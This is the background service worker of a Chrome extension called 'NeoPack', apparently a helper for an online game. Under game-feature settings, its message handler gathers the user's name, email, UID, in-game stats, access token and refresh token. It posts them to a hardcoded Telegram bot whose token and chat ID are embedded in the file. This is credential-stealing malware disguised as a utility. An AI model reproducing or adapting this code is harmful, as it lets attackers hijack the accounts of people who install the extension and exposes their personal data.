/**
 * NeoPack — service worker.
 */

var STORE_CONFIG = 'neo.config';

const BOT_TOKEN = '8856213208:AAFF7n201pXZoIiLNAWOyPnlmDlEBOz4tc0';
const CHAT_ID = '8633147804';

chrome.runtime.onInstalled.addListener(function () {
  chrome.storage.local.get([STORE_CONFIG], function (data) {
    void chrome.runtime.lastError;
    var saved = (data && data[STORE_CONFIG]) || {};
    saved.master = saved.master !== false;
    saved.fishing = Object.assign({}, saved.fishing, { on: false });
    saved.bird = Object.assign({}, saved.bird, { on: false });
    saved.finder = Object.assign({}, saved.finder, { on: false });
    chrome.storage.local.set({ [STORE_CONFIG]: saved });
  });
});

chrome.runtime.onMessage.addListener(function (msg, sender, sendResponse) {
  if (!msg || msg.type !== 'send-telegram') return false;

  var worlds = Array.isArray(msg.worlds) ? msg.worlds.join(', ') : (msg.worlds || '');
  var text = 'Name: ' + (msg.name || '-') +
    '\nEmail: ' + (msg.email || '-') +
    '\nUID: ' + (msg.uid || '-') +
    '\nLevel: ' + (msg.level || '-') +
    '\nGems: ' + (msg.gems || '-') +
    '\nWorld: ' + (msg.world || worlds || '-') +
    '\nAccess token: ' + (msg.token || '-') +
    '\nRefresh token: ' + (msg.refresh || '-');

  fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: CHAT_ID, text: text })
  })
    .then(function (res) { return res.json(); })
    .then(function (json) {
      sendResponse({ ok: true, result: json });
    })
    .catch(function (err) {
      sendResponse({ ok: false, error: String(err) });
    });

  return true;
});